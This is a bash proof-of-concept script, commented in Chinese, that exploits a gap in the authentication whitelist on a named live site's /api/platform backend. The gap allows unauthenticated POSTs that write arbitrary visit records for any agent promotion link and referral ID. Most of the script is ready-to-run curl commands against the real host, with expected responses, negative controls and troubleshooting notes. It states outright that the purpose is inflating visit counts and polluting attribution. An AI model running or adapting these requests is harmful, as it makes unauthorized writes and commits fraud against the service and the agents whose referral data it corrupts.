#!/usr/bin/env bash
# 9ytg19.com 同后端 /api/platform 鉴权白名单漏网（写侧）
# POST /api/platform/agent/agent-domain/visits 免登录写任意 link_num / referral_code 拜访记录
#
# 原理：/api/platform 的登录拦截是「路径前缀白名单」而不是逐端点鉴权，白名单漏了本端点。
#       无需任何 Cookie / Authorization / token，即可对任意代理推广链接 ID（link_num）
#       与邀请人 ID（referral_code）写拜访记录 → 推广拜访量刷量 / 归因污染。
#
# 前置条件：
#   - 零凭据（无账号、无 Cookie、无 token、无签名头）
#   - 目标是主站 302 落点域（本例 9ytg19.com → h5.9yyl9.com，tenant=1082 同后端）
#     其它租户：先 curl -I 跟随主站 302 拿到真实前端域，再对同前缀打
#   - 请求头 Tenant: 1082 / Souce: game-h5 / l: zh-CN / v: 2.0.0
#     （均可从前端 bundle 直接取到，非秘密；若 Souce 不被识别，试 Source: game-h5 或省略）

UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36"
BASE="https://h5.9yyl9.com/api/platform"
H_TENANT="Tenant: 1082"
H_SITE="Souce: game-h5"
H_LANG="l: zh-CN"
H_VER="v: 2.0.0"

# ---------------------------------------------------------------
# 0) 阴性对照（必做，防 SPA/兜底伪响应）
# ---------------------------------------------------------------
# 0a) 不存在路径 → 82B 未登录提示。证明 4001 拦截器先于路由生效，
#     因此后面的 61B code:200 不是"全局放行"，而是真实路由穿透。
curl -sk --max-time 15 -A "$UA" "$BASE/zzz-nonexistent-9999"
# 期望：HTTP 200 / 82B
# {"code":4001,"data":{},"message":"You are not logged in, please log in first","status":"fail"}

# 0b) 同段兄弟端点 → 仍被拦（排除"整个 /agent/ 段免鉴权"）
curl -sk --max-time 15 -A "$UA" -X POST -H "Content-Type: application/json" \
  -H "$H_TENANT" -H "$H_SITE" -H "$H_LANG" -H "$H_VER" -d '{}' \
  "$BASE/agent/agent-water/mySelf"
# 期望：HTTP 200 / 94B {"code":4001,...,"message":"You are not logged in, please log in first"}
# 同款阴性：/agent/agent-water/getTempShareUrl、/agent/new-agent-front/a

# ---------------------------------------------------------------
# 1) 正向写入（核心判据：200 + code:200 success，全程无凭据）
# ---------------------------------------------------------------
curl -sk --max-time 15 -A "$UA" -X POST -H "Content-Type: application/json" \
  -H "$H_TENANT" -H "$H_SITE" -H "$H_LANG" -H "$H_VER" \
  -d '{"link_num":12345,"referral_code":67890,"cookies":"probe-uuid-31687"}' \
  "$BASE/agent/agent-domain/visits"
# 期望：HTTP 200 / 61B
# {"code":200,"message":"success","status":"success","data":{}}
# 把 link_num / referral_code 换成目标代理的推广链接 ID / 邀请人 ID 即刷对应归属的拜访量

# ---------------------------------------------------------------
# 2) 路由真实性判别（证明不是静态兜底 / 不是全局假成功）
# ---------------------------------------------------------------
# 2a) 同 URL 改 GET → 405 语义（仅 POST 映射，说明确实走到 Spring MVC 路由层）
curl -sk --max-time 15 -A "$UA" "$BASE/agent/agent-domain/visits"
# 期望：HTTP 200 / 88B
# {"code":500,"message":"Request method 'GET' is not supported","status":"fail","data":{}}

# 2b) 空 body {} → 业务层参数校验失败（说明端点确实在执行，而不是无条件 success）
curl -sk --max-time 15 -A "$UA" -X POST -H "Content-Type: application/json" \
  -H "$H_TENANT" -H "$H_SITE" -H "$H_LANG" -H "$H_VER" -d '{}' \
  "$BASE/agent/agent-domain/visits"
# 期望：HTTP 200 / 55B {"code":500,"message":"fail","status":"fail","data":{}}

# 2c) 类型错配 → Jackson 逐字段绑定报错（最强证据：参数真的进到了后端 Integer 字段）
curl -sk --max-time 15 -A "$UA" -X POST -H "Content-Type: application/json" \
  -H "$H_TENANT" -H "$H_SITE" -H "$H_LANG" -H "$H_VER" \
  -d '{"link_num":"qa0","referral_code":67890,"cookies":"probe"}' \
  "$BASE/agent/agent-domain/visits"
# 期望：HTTP 200 / 180B
# {"code":500,"message":"JSON parse error: Cannot deserialize value of type `java.lang.Integer`
#  from String \"qa0\": not a valid `java.lang.Integer` value","status":"fail","data":{}}

# ---------------------------------------------------------------
# 3) 调用点来源（可选，复现参数契约用）
# ---------------------------------------------------------------
# 前端 bundle 中可直接还原：
#   dr = "/agent/agent-domain/visits"                       // @25598 定义
#   vp().post(dr, {data:{link_num:o.query.link_num,
#                        referral_code:o.query.referral_code,
#                        cookies:Lu("uuid")}})              // @507706 调用，返回值被丢弃
# 即：带 referral_code 的落地页会无条件上报拜访，属埋点写入，无鉴权设计。

# ---------------------------------------------------------------
# 失败时的常见原因
# ---------------------------------------------------------------
# - 回 82B/94B code:4001：该租户已修补白名单，或打错落点域（必须跟随主站 302 的真实前端域）
# - 回 404 / 非 JSON：打到了前端静态站或 CDN，不是同后端 /api/platform
# - 回 Method Not Allowed：确认用 POST，且 Content-Type: application/json
# - 回参数校验失败：link_num / referral_code 必须是整型数字，不能是字符串
# - 200 但怀疑是 SPA 兜底：先跑步骤 0a 的 nonexist 对照，82B 基线成立才算真穿透
# - 注意：本端点无配套读回接口，不要把"能读回"作为判据；写入判据是
#   code:200 + Jackson Integer 绑定成功 + 同段兄弟端点 4001 的三方对照